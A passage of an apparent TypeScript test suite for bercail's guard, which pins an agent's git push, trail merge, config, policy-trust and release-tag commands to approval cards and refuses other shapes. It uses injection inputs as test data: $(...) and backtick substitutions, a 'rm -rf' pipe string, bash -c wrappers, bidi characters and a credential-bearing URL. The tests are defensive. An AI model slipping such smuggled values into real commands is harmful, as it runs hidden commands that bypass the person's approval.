  publishBranches();
  trail([change(7)]);
  const merge = op(`cd ${repo} && entire trail merge 41`);
  // Only origin has the new commits. Checking them must not move the checkout's refs.
  const there = (...args: string[]) => execFileSync("git", ["-C", origin, ...args], { encoding: "utf8" }).trim();
  const tip = there("commit-tree", "main^{tree}", "-p", "main", "-m", "next");
  there("update-ref", "refs/heads/main", tip);
  const refs = git("for-each-ref");
  await expect(pinOperation(merge)).rejects.toThrow(/app\/7 .*behind main on origin/);
  const head = there("commit-tree", "main^{tree}", "-p", "main", "-m", "caught up");
  there("update-ref", "refs/heads/feature", head);
  trail([change(7, { mergeability: { head_sha: head } })]);
  await expect(pinOperation(merge)).resolves.toMatchObject({ head });
  expect(git("for-each-ref")).toBe(refs);
  expect(existsSync(join(repo, ".git/FETCH_HEAD"))).toBe(false);
});

test("a bare trail merge ignores local replacements that make the branch appear up to date", async () => {
  git("commit", "-q", "--allow-empty", "-m", "next");
  git("checkout", "-q", "feature");
  git("commit", "-q", "--allow-empty", "-m", "topic");
  publishBranches();
  git("replace", "--graft", "feature", "main");
  trail([change(7)]);
  await expect(pin(`cd ${repo} && entire trail merge 41`)).rejects.toThrow(/behind main on origin/);
});

test.each([
  [
    "a head origin's branch is not at",
    { mergeability: { head_sha: "e".repeat(40) } },
    /origin's feature is [0-9a-f]{12}, not eeeeeeeeeeee/,
  ],
  ["another repo's change", { repositoryId: "01OTHER" }, /app\/7 is a change of app, not of the repo/],
  ["a change with no branch", { branch: null }, /no branch for app\/7/],
  ["a change whose base is missing", { base: "gone" }, /origin has no commit for gone/],
])("a bare trail merge of %s does not pin", async (_name, extra, why) => {
  publishBranches();
  trail([change(7, extra)]);
  await expect(pin(`cd ${repo} && entire trail merge 41`)).rejects.toThrow(why);
});

test("a bare trail merge cannot match two missing repository IDs", async () => {
  publishBranches();
  writeFileSync(join(dir, "repo.json"), "{}");
  trail([change(7, { repositoryId: undefined })]);
  await expect(pin(`cd ${repo} && entire trail merge 41`)).rejects.toThrow(/no repo ID/);
});

test("a bare trail merge reports missing history in a shallow clone instead of calling the change behind", async () => {
  git("checkout", "-q", "feature");
  git("commit", "-q", "--allow-empty", "-m", "after");
  publishBranches();
  const shallow = join(dir, "shallow");
  execFileSync("git", ["clone", "-q", "-b", "main", "--depth=1", "--no-single-branch", `file://${origin}`, shallow]);
  trail([change(7)]);
  await expect(pin(`cd ${shallow} && entire trail merge 41`)).rejects.toThrow(/shallow clone/);
});

test("a bare trail merge whose origin cannot be read is unchecked", async () => {
  trail([change(7)]);
  git("remote", "set-url", "origin", join(dir, "gone.git"));
  await expect(pin(`cd ${repo} && entire trail merge 41`)).rejects.toThrow(Unchecked);
});

// bercail-5gli: Entire merges a trail with every trail beneath it in its stack, so a card
// pins them, and a stack it cannot read pins as unknown, never as no stack.
test("a trail merge pins the trails beneath its change in its stack, bottom first, and a stack it cannot read as null", async () => {
  publishBranches();
  trail([change(7)]);
  const merge = op(`cd ${repo} && entire trail merge 41`);
  const member = (n: number, extra: Record<string, unknown> = {}) => ({ trail_number: n, status: "open", ...extra });
  // The server's stack: its members bottom first, and the change's position, counted from 1.
  const at = (position: unknown, ...members: unknown[]) => ({
    base: "main",
    position,
    pull_requests: members,
  });
  stack(at(3, member(5), member(6), member(7, { current: true }), member(8)));
  const stacked = await pinOperation(merge);
  expect(stacked).toMatchObject({ change: "app/7", stack: { beneath: ["app/5", "app/6"], base: "main" } });
  // A trail beneath that comes or goes is a change the card did not show.
  stack(at(2, member(6), member(7, { current: true })));
  expect(changedFacts(stacked, await pinOperation(merge))).toStrictEqual(["stack changed"]);
  stack(at(1, member(7, { current: true }), member(8)));
  expect(await pinOperation(merge)).toMatchObject({ stack: { beneath: [], base: "main" } });
  const unread = async (answer: string) => {
    writeFileSync(join(dir, "stack.json"), answer);
    return ((await pinOperation(merge)) as { stack: unknown }).stack;
  };
  for (const answer of [
    JSON.stringify({ stack: null, unavailable: true }),
    JSON.stringify({}),
    "not json",
    JSON.stringify({ stack: at(1, member(5)) }),
    JSON.stringify({ stack: at(2, { status: "open" }, member(7, { current: true })) }),
    JSON.stringify({ stack: { ...at(2, member(5), member(7, { current: true })), base: undefined } }),
    JSON.stringify({ stack: { ...at(1, member(7, { current: true })), base: "main\nyes" } }),
    // A list that leaves out trails beneath the change, or names another as current.
    JSON.stringify({ stack: at(2, member(7, { current: true })) }),
    JSON.stringify({ stack: at(undefined, member(7, { current: true })) }),
    JSON.stringify({ stack: at(2, member(6), member(8, { current: true })) }),
  ])
    expect(await unread(answer), answer).toBeNull();
  // entire failing on the stack alone still pins the merge, with its stack unknown.
  writeFileSync(
    join(dir, "bin/entire"),
    `#!/bin/sh\n[ "$2" = stack ] && { echo 'network down' >&2; exit 1; }\n` +
      `[ "$1" = repo ] && exec cat '${dir}/repo.json'\ncat '${dir}/trail.json'\n`,
  );
  expect(await pinOperation(merge)).toMatchObject({ change: "app/7", stack: null });
});

test.each([
  ["a second command", (r: string) => `git -C ${r} push origin feature; true`],
  ["a pipe", (r: string) => `git -C ${r} push origin feature | cat`],
  ["two cds", (r: string) => `cd / && cd ${r} && git push origin feature`],
  ["a substitution", (r: string) => `git -C ${r} push origin $(echo feature)`],
  ["a variable", (r: string) => `git -C ${r} push $REMOTE feature`],
  ["a variable in double quotes", (r: string) => `cd ${r} && entire brain remember "see $HOME" --json`],
  ["a substitution in double quotes", (r: string) => `cd ${r} && entire brain remember "see \`id\`" --json`],
  ["a backslash", (r: string) => `cd ${r} && entire brain remember it\\'s --json`],
  ["an unclosed quote", (r: string) => `cd ${r} && entire brain remember 'see --json`],
  ["a newline in quotes", (r: string) => `cd ${r} && entire brain remember 'one\ntwo' --json`],
  ["a glob", (r: string) => `cd ${r} && entire brain remember *.md --json`],
  ["a tilde", () => "entire brain remember x --path ~/notes"],
  ["a brace expansion", (r: string) => `cd ${r} && entire brain remember {a,b} --json`],
  ["a comment", (r: string) => `cd ${r} && entire trail link 41 # note`],
  ["a background &", (r: string) => `cd ${r} && entire trail link 41 &`],
  ["an ||", (r: string) => `cd ${r} && entire trail link 41 || true`],
  ["a wrapper", (r: string) => `cd ${r} && timeout 60 entire trail link 41`],
  ["a shell", (r: string) => `cd ${r} && bash -c 'entire trail link 41'`],
  ["a shell by its path", (r: string) => `cd ${r} && /bin/sh -c 'entire trail merge 41'`],
  ["a shell script", (r: string) => `cd ${r} && sh ./publish.sh`],
  // bash's cd reads these otherwise than a path: a literal ~, HOME, an error, CDPATH.
  ["a quoted ~ cd", () => "cd '~' && entire trail link 41"],
  ["a cd --", () => "cd -- && entire trail link 41"],
  ["an empty cd", () => "cd '' && entire trail link 41"],
  ["a relative cd", () => "cd repo && entire trail link 41"],
  // The guard's checks drop an empty word, which the worker would pass.
  ["an empty argument", (r: string) => `cd ${r} && entire brain remember --path '' note`],
  ["a lone surrogate", (r: string) => `cd ${r} && entire brain remember 'a\ud800b' --json`],
  ["a bidi override", (r: string) => `cd ${r} && entire brain remember 'a\u202eb' --json`],
  ["a zero-width space", (r: string) => `cd ${r} && entire brain remember 'a\u200bb' --json`],
  ["a redirect", (r: string) => `git -C ${r} push origin feature 2>/dev/null`],
  ["a flag", (r: string) => `git -C ${r} push -q origin feature`],
  ["an env prefix", (r: string) => `GIT_SSH_COMMAND=ssh git -C ${r} push origin feature`],
  ["no refspec", (r: string) => `git -C ${r} push origin`],
  ["a URL for a remote", (r: string) => `git -C ${r} push /srv/other.git feature`],
  ["a cleanup flag", (r: string) => `bercail cleanup --force ${r}`],
  ["a trail merge flag", (r: string) => `cd ${r} && entire trail merge 41 --force`],
  // entire trail merge takes no --change; bercail job merge does.
  ["a trail merge --change", (r: string) => `cd ${r} && entire trail merge 41 --change app/7`],
  ["a push by its path", (r: string) => `/usr/bin/git -C ${r} push -q origin feature`],
  // What the guard asks about as a merge or a cleanup never becomes a plain command.
  ["a trail merge after a selector", (r: string) => `cd ${r} && entire --context work trail merge 41`],
  ["a trail merge with a flag inside its path", (r: string) => `cd ${r} && entire trail --branch feature merge`],
  ["a cleanup after a flag", (r: string) => `bercail -q cleanup ${r}`],
  ["a cleanup --gone of a relative path", () => "bercail cleanup --gone repo.gone"],
  ["a cleanup --gone of two paths", (r: string) => `bercail cleanup --gone ${r}.a ${r}.b`],
  ["a cleanup --gone of no path", () => "bercail cleanup --gone"],
  ["a cleanup --gone after its path", (r: string) => `bercail cleanup ${r}.gone --gone`],
  ["a cleanup --gone with ..", (r: string) => `bercail cleanup --gone ${r}/../repo.gone`],
  ["a job merge after a flag", (r: string) => `bercail -q job merge trail:41 --repo ${r}`],
  ["a relative folder with no cwd", () => "git -C repo push origin feature"],
  ["a folder with ..", (r: string) => `git -C ${r}/../repo push origin feature`],
  ["a cd with ..", (r: string) => `cd ${r}/.. && entire trail merge 41`],
  ["a cleanup with ..", (r: string) => `bercail cleanup ${r}/../repo.topic`],
  ["a job merge flag", (r: string) => `bercail job merge trail:41 --repo ${r} --force`],
  ["a job merge of a bare number", (r: string) => `bercail job merge 41 --repo ${r}`],
  ["a job merge of a change not <repo>/<n>", (r: string) => `bercail job merge trail:41 --change 7 --repo ${r}`],
  ["a job merge with two --repo", (r: string) => `bercail job merge trail:41 --repo ${r} --repo /`],
  ["a job merge --repo with ..", (r: string) => `bercail job merge trail:41 --repo ${r}/../repo`],
])("%s is not one operation", (_name, command) => {
  expect(typeof guardOperation(command(repo), _name.includes("no cwd") ? undefined : "/", dir)).toBe("string");
});

test("any other one command is its words as written, quoted text and all, run in its folder's real path", async () => {
  symlinkSync(repo, join(dir, "here"));
  const text = 'never `rm -rf` | cat; a && b > c $(d) $HOME \\ "q" it\'s';
  const argv = ["entire", "brain", "remember", text, "--path=docs/a b", "--json"];
  // Each quote the shell takes away, single or double, and text next to a bare word.
  const quoted = `entire brain remember '${text.replaceAll("'", "'\"'\"'")}' --path='docs/a b' "--json"`;
  expect(op(`cd ${join(dir, "here")} && ${quoted}`)).toStrictEqual({
    kind: "command",
    dir: join(dir, "here"),
    argv,
  });
  const facts = await pin(`cd ${join(dir, "here")} && ${quoted}`);
  expect(facts).toStrictEqual({ kind: "command", dir: repo, argv });
  expect(runOf(facts)).toStrictEqual({ argv, cwd: repo });
  // Shown as the shell would read it back: the same words again.
  expect(argvText(argv)).toBe(`entire brain remember '${text.replaceAll("'", `'"'"'`)}' '--path=docs/a b' --json`);
  expect(argvText(["echo", "it's", "a b"])).toBe(`echo "it's" 'a b'`);
  for (const words of [argv, ["echo", "it's", "a b"]]) expect(op(argvText(words), repo)).toMatchObject({ argv: words });
  expect(op(`cd ${repo} && entire trail link 41 --branch feature --base main`)).toStrictEqual({
    kind: "command",
    dir: repo,
    argv: ["entire", "trail", "link", "41", "--branch", "feature", "--base", "main"],
  });
  // Its folder moved under it: the card is stale.
  rmSync(join(dir, "here"));
  symlinkSync(dir, join(dir, "here"));
  expect(changedFacts(facts, await pin(`cd ${join(dir, "here")} && ${quoted}`))).toStrictEqual(["dir changed"]);
});

test("only Shep can propose a command routine, and its arguments are data, not preview flags", async () => {
  vi.stubEnv("BERCAIL_BIN", join(process.cwd(), "bin/bercail"));
  const command = `bercail routine enable mine --at 13:00 --command '["query", "--help", "--dry-run"]'`;
  for (const role of ["shep", "lead", "builder", "judge", "autopilot", "shep-bg"]) {
    const decision = decideBash(command, { role, hasUI: true, cwd: repo });
    expect(decision.action, role).toBe(role === "shep" ? "ask" : "block");
  }
  expect(await pin(command, repo)).toMatchObject({
    diff: expect.stringContaining('+command = ["query", "--help", "--dry-run"]'),
  });
  for (const flag of ["--version", "--help", "--completions bash"]) {
    await expect(pin(`${command} ${flag}`, repo)).rejects.toThrow(/no config diff/);
  }
});

test("a config change pins bercail itself, the lines its --dry-run changes and their hash, writes nothing, and is stale once they read otherwise", async () => {
  const cli = join(process.cwd(), "bin/bercail");
  vi.stubEnv("BERCAIL_BIN", cli);
  const config = join(dir, ".config/bercail/config.toml");
  mkdirSync(join(dir, ".config/bercail"), { recursive: true });
  writeFileSync(config, "[shep]\nrollover = false # mine\n");
  const facts = await pin("/elsewhere/bercail config set shep rollover true", repo);
  const diff = `--- ${config}\n+++ ${config}\n-rollover = false # mine\n+rollover = true # mine`;
  const argv = [
    "bercail",
    "config",
    "set",
    "shep",
    "rollover",
    "true",
    "--expect",
    createHash("sha256").update(diff).digest("hex"),
  ];
  expect(facts).toStrictEqual({ kind: "command", dir: repo, argv, diff });
  expect(runOf(facts)).toStrictEqual({ argv: [cli, ...argv.slice(1)], cwd: repo });
  for (const flag of ["--version", "--help", "--completions bash"]) {
    await expect(pin(`bercail config set bstack claude ${flag}`, repo)).rejects.toThrow(/no config diff/);
  }
  const literal = await pin("bercail config set bstack claude -- --version", repo);
  expect(literal).toMatchObject({ diff: expect.stringContaining('+claude = "--version"') });
  expect(runOf(literal).argv.slice(-4)).toEqual([
    "--expect",
    expect.stringMatching(/^[a-f0-9]{64}$/),
    "--",
    "--version",
  ]);
  expect(readFileSync(config, "utf8")).toBe("[shep]\nrollover = false # mine\n");
  expect(await pin(`cd ${repo} && bercail routine enable deps`)).toMatchObject({
    diff: `--- ${config}\n+++ ${config}\n+\n+[routine.deps]\n+run = "deps"\n+at = "08:00"`,
  });
  // The person changed it meanwhile; the program Shep named is never the one that runs.
  writeFileSync(config, "[shep]\nrollover = true\n");
  const now = await pin("bercail config set shep rollover true", repo);
  expect(changedFacts(facts, now)).toStrictEqual(["argv changed", "diff changed"]);
  expect(now).toMatchObject({ diff: `unchanged: ${config}` });
  // What bercail refuses is refused before any card, in its words, and a hash is the guard's to give.
  await expect(pin("bercail config set shep nope 1", repo)).rejects.toThrow(/bercail reads no \[shep\] nope/);
  await expect(pin("bercail -v config set shep rollover true", repo)).rejects.toThrow(/handed off only as bercail/);
  await expect(pin(`bercail config set shep rollover true --expect ${"0".repeat(64)}`, repo)).rejects.toThrow(
    /handed off only as bercail/,
  );
});

test("a policy trust pins bercail itself in the repo's real path, the file's sha256, its main checkout and what its preview shows, never defaults, and is stale once the file changes", async () => {
  const cli = join(process.cwd(), "bin/bercail");
  vi.stubEnv("BERCAIL_BIN", cli);
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  mkdirSync(join(repo, ".bercail"));
  writeFileSync(join(repo, ".bercail/policy.toml"), 'push = "main"\n');
  const hash = createHash("sha256").update('push = "main"\n').digest("hex");
  symlinkSync(repo, join(dir, "here"));
  const facts = await pin(`/elsewhere/bercail policy trust ${join(dir, "here")}`, dir);
  const argv = ["bercail", "policy", "trust-pinned", hash, repo, repo];
  expect(facts).toMatchObject({
    kind: "command",
    dir: repo,
    argv,
    trust: expect.stringMatching(
      new RegExp(`^sha256: ${hash}\nrepo: +${repo}\nfile: +${repo}/\\.bercail/policy\\.toml\n[^]*\n\\+push = "main"$`),
    ),
  });
  expect(runOf(facts)).toStrictEqual({ argv: [cli, ...argv.slice(1)], cwd: repo });
  expect(existsSync(join(dir, "state/bercail/policy-trust.json"))).toBe(false);
  // Only the person's Allow trusts it: nobody answering is a Deny.
  expect(await guardDefault(facts)).toStrictEqual({
    defaults: false,
    why: "trusting a repo's policy file is the person's call, and only their Allow makes it",
  });
  for (const cli of ["bercail", "src/main.ts", "libexec/bercail.mjs"])
    expect(await pin(`${cli} policy trust`, repo)).toStrictEqual(facts);
  // The file changed meanwhile: another hash, so the card is stale.
  writeFileSync(join(repo, ".bercail/policy.toml"), 'push = "branch"\n');
  expect(changedFacts(facts, await pin(`bercail policy trust ${repo}`, dir))).toStrictEqual([
    "argv changed",
    "trust changed",
  ]);
  // Any other shape is refused before any card, and a hash is the guard's to give.
  for (const words of [
    `trust --expect ${hash}`,
    "trust --dry-run",
    `trust ${repo} ${repo}`,
    `trust-pinned ${hash} ${repo} ${repo}`,
  ])
    await expect(pin(`bercail policy ${words}`, repo)).rejects.toThrow(
      /handed off only as bercail policy trust \[repo\]/,
    );
  await expect(pin("bercail policy init policy trust", repo)).rejects.toThrow(/handed off only as/);
  // Text the card could not show as it is: no card, so nothing to approve unseen.
  for (const text of [
    'rules = "a\u001b[2Kb"\n',
    'rules = "\u202eniam = hsup"\n',
    Buffer.from([0x23, 0xff, 0x0a]),
    // A NUL makes diff call the file binary: the card shows its bytes or nothing, never a summary.
    'push = "main"\n\u0000\n',
  ]) {
    writeFileSync(join(repo, ".bercail/policy.toml"), text);
    await expect(pin(`bercail policy trust ${repo}`, dir)).rejects.toThrow(/a card cannot show as it is/);
  }
  rmSync(join(repo, ".bercail"), { recursive: true });
  await expect(pin(`bercail policy trust ${repo}`, dir)).rejects.toThrow(/does not exist; nothing to trust/);
});

test("a tool update goes to a command card that pins its folder and words, runs them as an argv, and never defaults", async () => {
  const argv = ["bercail", "tool", "update", "entire", "--version", "0.14.1", "--path", "/home/me/.local/bin/entire"];
  const command = `cd ${repo} && bercail tool update entire --version 0.14.1 --path /home/me/.local/bin/entire`;
  expect(op(command)).toStrictEqual({ kind: "command", dir: repo, argv });
  const facts = await pin(command);
  expect(facts).toStrictEqual({ kind: "command", dir: repo, argv });
  expect(runOf(facts)).toStrictEqual({ argv, cwd: repo });
  expect((await guardDefault(facts)).defaults).toBe(false);
});

test("an annotated release tag pins the repo's real path, its git dir and a commit by hash, runs git tag -a on it, never defaults, and is stale once its repo moves", async () => {
  symlinkSync(repo, join(dir, "here"));
  const head = git("rev-parse", "HEAD");
  const words = ["git", "tag", "-a", "v1.2.0", "-m", "Release v1.2.0", head];
  const argv = ["git", "--no-replace-objects", ...words.slice(1)];
  const command = `git -C ${join(dir, "here")} tag -a v1.2.0 -m 'Release v1.2.0' ${head}`;
  expect(op(command)).toStrictEqual({ kind: "command", dir: join(dir, "here"), argv: words });
  const facts = await pin(command);
  expect(facts).toStrictEqual({
    kind: "command",
    dir: repo,
    argv,
    tag: `It makes the annotated tag refs/tags/v1.2.0 of commit ${head} in the repo whose git dir is ${join(repo, ".git")}, and pushes nothing.`,
  });
  expect(await pin(`cd ${repo} && git tag -a v1.2.0 -m 'Release v1.2.0' ${head}`)).toStrictEqual(facts);
  expect(runOf(facts)).toStrictEqual({ argv, cwd: repo });
  // Only the person's Allow makes a release tag: nobody answering is a Deny.
  expect(await guardDefault(facts)).toStrictEqual({
    defaults: false,
    why: "a release tag is the person's call, and only their Allow makes it",
  });
  // Its folder now leads to another repo with the same commit: the card is stale.
  const other = join(dir, "other");
  execFileSync("git", ["clone", "-q", repo, other]);
  rmSync(join(dir, "here"));
  symlinkSync(other, join(dir, "here"));
  expect(changedFacts(facts, await pin(command))).toStrictEqual(["dir changed", "tag changed"]);
  // What the worker runs makes an annotated tag of the pinned commit, not a lightweight one,
  // and names its type as stored, whatever a replace ref says it is.
  git("replace", "-f", head, git("rev-parse", "HEAD^{tree}"));
  expect(await pin(command.replace(join(dir, "here"), repo))).toStrictEqual(facts);
  execFileSync(runOf(facts).argv[0], runOf(facts).argv.slice(1), { cwd: repo });
  git("replace", "-d", head);
  expect(git("cat-file", "-p", "refs/tags/v1.2.0")).toMatch(new RegExp(`^object ${head}\ntype commit\n`));
  expect(git("cat-file", "-t", "refs/tags/v1.2.0")).toBe("tag");
  expect(git("rev-parse", "refs/tags/v1.2.0^{commit}")).toBe(head);
  expect(git("tag", "-l", "--format=%(contents:subject)", "v1.2.0")).toBe("Release v1.2.0");
  // Once the tag is there, a card for it no longer pins: a release tag is made once.
  await expect(pin(`git -C ${repo} tag -a v1.2.0 -m v1.2.0 ${head}`)).rejects.toThrow(
    /refs\/tags\/v1\.2\.0 already exists/,
  );
  // So is a symbolic ref of that name that leads nowhere, which git tag would write through.
  git("symbolic-ref", "refs/tags/v1.3.0", "refs/heads/nowhere");
  await expect(pin(`git -C ${repo} tag -a v1.3.0 -m v1.3.0 ${head}`)).rejects.toThrow(
    /refs\/tags\/v1\.3\.0 already exists/,
  );
  // A hash of a tree, a blob or no object is not a commit, whatever it resolves to.
  writeFileSync(join(dir, "blob"), "not a commit\n");
  for (const hash of [
    git("rev-parse", "HEAD^{tree}"),
    git("hash-object", "-w", join(dir, "blob")),
    git("rev-parse", "refs/tags/v1.2.0"),
    "0".repeat(40),
  ])
    await expect(pin(`git -C ${repo} tag -a v1.4.0 -m v1.4.0 ${hash}`)).rejects.toThrow(`${hash} is not a commit`);
  // 64 hex digits in a SHA-1 repo are a ref's name, which can move: not a hash.
  const named = "a".repeat(64);
  git("branch", named, head);
  await expect(pin(`git -C ${repo} tag -a v1.4.0 -m v1.4.0 ${named}`)).rejects.toThrow(
    `${named} is not a commit's full hash`,
  );
  // 40 of a SHA-256 repo's 64 are an abbreviation.
  const wide = join(dir, "wide");
  execFileSync("git", ["init", "-q", "--object-format=sha256", wide]);
  execFileSync("git", ["-C", wide, "commit", "-q", "--allow-empty", "-m", "one"]);
  const full = execFileSync("git", ["-C", wide, "rev-parse", "HEAD"], { encoding: "utf8" }).trim();
  await expect(pin(`git -C ${wide} tag -a v1.4.0 -m v1.4.0 ${full.slice(0, 40)}`)).rejects.toThrow(
    "is not a commit's full hash",
  );
  expect(await pin(`git -C ${wide} tag -a v1.4.0 -m v1.4.0 ${full}`)).toMatchObject({
    argv: expect.arrayContaining([full]),
  });
});

test.each([
  ["a lightweight tag", (r: string) => `git -C ${r} tag v1.2.0`],
  ["a tag of no commit", (r: string) => `git -C ${r} tag -a v1.2.0 -m v1.2.0`],
  ["a commit by a ref's name", (r: string) => `git -C ${r} tag -a v1.2.0 -m v1.2.0 main`],
  ["a commit by a short hash", (r: string) => `git -C ${r} tag -a v1.2.0 -m v1.2.0 ${"a".repeat(12)}`],
  ["a commit by a hash and a path", (r: string) => `git -C ${r} tag -a v1.2.0 -m v1.2.0 ${"a".repeat(40)}:file`],
  ["a forced tag", (r: string) => `git -C ${r} tag -f -a v1.2.0 -m v1.2.0 ${"a".repeat(40)}`],
  ["a signed tag", (r: string) => `git -C ${r} tag -s v1.2.0 -m v1.2.0 ${"a".repeat(40)}`],
  ["a tag delete", (r: string) => `git -C ${r} tag -d v1.2.0`],
  ["a tag not named v<version>", (r: string) => `git -C ${r} tag -a latest -m latest ${"a".repeat(40)}`],
  ["a tag named v<version> with ..", (r: string) => `git -C ${r} tag -a v1.2.0-rc..1 -m v1 ${"a".repeat(40)}`],
  ["a commit read as a flag", (r: string) => `git -C ${r} tag -a v1.2.0 -m v1.2.0 --sign`],
  ["a message from a file", (r: string) => `git -C ${r} tag -a v1.2.0 -F notes ${"a".repeat(40)}`],
])("%s is not a release tag's card", (_name, command) => {
  expect(guardOperation(command(repo), "/", dir)).toMatch(
    /a tag is handed off only as git \[-C DIR\] tag -a v<version> -m <message> <commit hash>/,
  );
});

test("a bercail from before the card trusts nothing when the guard pins a policy trust or its worker runs it", async () => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const store = join(dir, "state/bercail/policy-trust.json");
  // As lib/policy.sh had it: trust takes its first word as the repo and ignores the rest.
  const old = join(dir, "bin/old-bercail");
  writeFileSync(
    old,
    `#!/bin/sh\n[ "$1 $2" = "policy trust" ] || { echo usage >&2; exit 1; }\n` +
      `git -C "\${3:-.}" rev-parse --show-toplevel >/dev/null 2>&1 || { echo "\${3:-.} is not a git checkout" >&2; exit 1; }\n` +
      `mkdir -p '${dir}/state/bercail' && echo '{}' > '${store}' && echo trusted\n`,
    { mode: 0o755 },
  );
  mkdirSync(join(repo, ".bercail"));
  writeFileSync(join(repo, ".bercail/policy.toml"), 'push = "main"\n');
  vi.stubEnv("BERCAIL_BIN", old);
  await expect(pin(`bercail policy trust ${repo}`, dir)).rejects.toThrow(/usage/);
  // The worker's argv, pinned by this bercail, run by the old one.
  vi.stubEnv("BERCAIL_BIN", join(process.cwd(), "bin/bercail"));
  const { argv, cwd } = runOf(await pin(`bercail policy trust ${repo}`, dir));
  // Refused by its verb, whatever folders the repo holds.
  mkdirSync(join(repo, argv[3]));
  expect(() => execFileSync(old, argv.slice(1), { cwd, stdio: "pipe" })).toThrow(/usage/);
  expect(existsSync(store)).toBe(false);
});

test("a push to an entire:// remote pins its URL, and the card names the Entire project", async () => {
  const url = "entire://aws-us-east-2.entire.io/et/lesentiel/lesentiel";
  git("remote", "set-url", "origin", url);
  const facts = await pin(`git -C ${repo} push origin feature`);
  expect(facts).toMatchObject({ kind: "push", url });
  expect(opTarget(facts)).toBe(`the Entire project et/lesentiel/lesentiel (${url}) refs/heads/feature`);
  expect(runOf(facts).argv).toContain(url);
  // Still no credential or query.
  for (const bad of [
    "entire://bot@aws-us-east-2.entire.io/et/a/b",
    "entire://aws-us-east-2.entire.io/et/a/b?token=x",
  ]) {
    git("remote", "set-url", "origin", bad);
    await expect(pin(`git -C ${repo} push origin feature`)).rejects.toThrow(/not one a card can show/);
  }
});

test.each([
  ["a git -C to a folder it cannot read", async () => `git -C ${join(dir, "missing")} push origin feature`, /missing/],
  [
    "a remote with two push URLs",
    async () => {
      git("remote", "set-url", "--add", "--push", "origin", origin);
      git("remote", "set-url", "--add", "--push", "origin", join(dir, "mirror.git"));
      return `git -C ${repo} push origin feature`;
    },
    /must push to one URL, not 2/,
  ],
  [
    "a URL with a credential",
    async () => {
      git("remote", "set-url", "origin", "https://bot:s3cret@example.invalid/app.git");
      return `git -C ${repo} push origin feature`;
    },
    /not one a card can show/,
  ],
  [
    "a URL a url.* rule rewrites again",
    async () => {
      // git sends to the rewritten URL, which a push to it as written rewrites once more.
      execFileSync("git", ["init", "-q", "--bare", join(dir, "rewritten.git")]);
      git("config", `url.${join(dir, "rewritten.git")}.insteadOf`, origin);
      git("config", `url.${join(dir, "third.git")}.pushInsteadOf`, join(dir, "rewritten"));
      return `git -C ${repo} push origin feature`;
    },
    /rewrites origin's push URL/,
  ],
  [
    "a URL a rule with a space in its key rewrites again",
    async () => {
      // git sends to rewritten.git, which a rule keyed by a URL with a space rewrites once more.
      execFileSync("git", ["init", "-q", "--bare", join(dir, "rewritten.git")]);
      git("config", `url.${join(dir, "rewritten.git")}.insteadOf`, origin);
      git("config", `url.${join(dir, "with space.git")}.pushInsteadOf`, join(dir, "rewritten"));
      return `git -C ${repo} push origin feature`;
    },
    /rewrites origin's push URL/,
  ],
  [
    "a local URL through ..",
    async () => {
      git("remote", "set-url", "origin", `${dir}/repo/../origin.git`);
      return `git -C ${repo} push origin feature`;
    },
    /names a folder with \. or \.\./,
  ],
  [
    "a file:// URL, whose %-escapes git decodes",
    async () => {
      git("remote", "set-url", "origin", `file://${origin}`);
      return `git -C ${repo} push origin feature`;
    },
    /is a file:\/\/ URL; set it to the repo's path/,
  ],
  [
    "a tag",
    async () => {
      git("tag", "v1");
      return `git -C ${repo} push origin v1`;
    },
    /does not push to a branch/,
  ],
  ["a hash to a short name", async () => `git -C ${repo} push origin ${git("rev-parse", "HEAD")}:feature`, /short/],
  // git matches a short destination against the remote's refs: a tag v1 there gets the push.
  ["a branch to a short name", async () => `git -C ${repo} push origin feature:v1`, /write refs\/heads\/v1/],
  [
    "a branch remote.<name>.push maps elsewhere",
    async () => {
      git("config", "remote.origin.push", "refs/heads/feature:refs/heads/other");
      return `git -C ${repo} push origin feature`;
    },
    /remote.<name>.push decides where feature goes/,
  ],
  ["a delete", async () => `git -C ${repo} push origin :feature`, /not one source/],
  ["one branch twice", async () => `git -C ${repo} push origin feature feature`, /same branch twice/],
  ["a cleanup of a folder inside a worktree", async () => `bercail cleanup ${join(repo, ".git")}`, /./],
  [
    "a trail with several open changes",
    async () => {
      trail([change(6), change(7)]);
      return `cd ${repo} && entire trail merge 41`;
    },
    /2 open changes; name one/,
  ],
  [
    "a trail entire cannot show",
    async () => {
      chmodSync(join(dir, "bin/entire"), 0o644);
      return `cd ${repo} && entire trail merge 41`;
    },
    /entire trail show failed/,
  ],
])("%s does not pin", async (_name, setup, why) => {
  await expect(pinOperation(op(await setup(), "/"))).rejects.toThrow(why);
});

test("each pinned fact that moves is named: a -C destination, the push URL, the trail's open change", async () => {
  const other = join(dir, "other");
  execFileSync("git", ["clone", "-q", repo, other]);
  execFileSync("git", ["-C", other, "remote", "set-url", "origin", origin]);
  // The same words and cwd, but the folder -C names now points elsewhere.
  symlinkSync(repo, join(dir, "here"));
  const push = op(`git -C ${join(dir, "here")} push origin main`);
  const was = await pinOperation(push);
  rmSync(join(dir, "here"));
  symlinkSync(other, join(dir, "here"));
  expect(changedFacts(was, await pinOperation(push))).toStrictEqual(["dir changed", "gitDir changed"]);
  // A local remote through a symlink is pinned by its real path: moving the link moves the URL.
  execFileSync("git", ["init", "-q", "--bare", join(dir, "second.git")]);
  symlinkSync(origin, join(dir, "link.git"));
  git("remote", "set-url", "origin", join(dir, "link.git"));
  const linked = await pinOperation(op(`git -C ${repo} push origin main`));
  expect(linked).toMatchObject({ url: origin });
  rmSync(join(dir, "link.git"));
  symlinkSync(join(dir, "second.git"), join(dir, "link.git"));
  expect(changedFacts(linked, await pinOperation(op(`git -C ${repo} push origin main`)))).toStrictEqual([
    "url changed",
  ]);
  git("remote", "set-url", "origin", join(dir, "elsewhere.git"));
  execFileSync("git", ["init", "-q", "--bare", join(dir, "elsewhere.git")]);
  const fromRepo = op(`git -C ${repo} push origin main`);
  const atRepo = await pinOperation(fromRepo);
  git("remote", "set-url", "origin", origin);
  expect(changedFacts(atRepo, await pinOperation(fromRepo))).toStrictEqual(["url changed"]);
  publishBranches();
  trail([change(6, { status: "merged" }), change(7)]);
  const merge = op(`cd ${repo} && entire trail merge 41`);
  const before = await pinOperation(merge);
  trail([change(6, { status: "merged" }), change(8)]);
  expect(changedFacts(before, await pinOperation(merge))).toStrictEqual(["change changed"]);
  git("checkout", "-q", "feature");
  git("commit", "-q", "--allow-empty", "-m", "next");
  publishBranches();
  trail([change(6, { status: "merged" }), change(7)]);
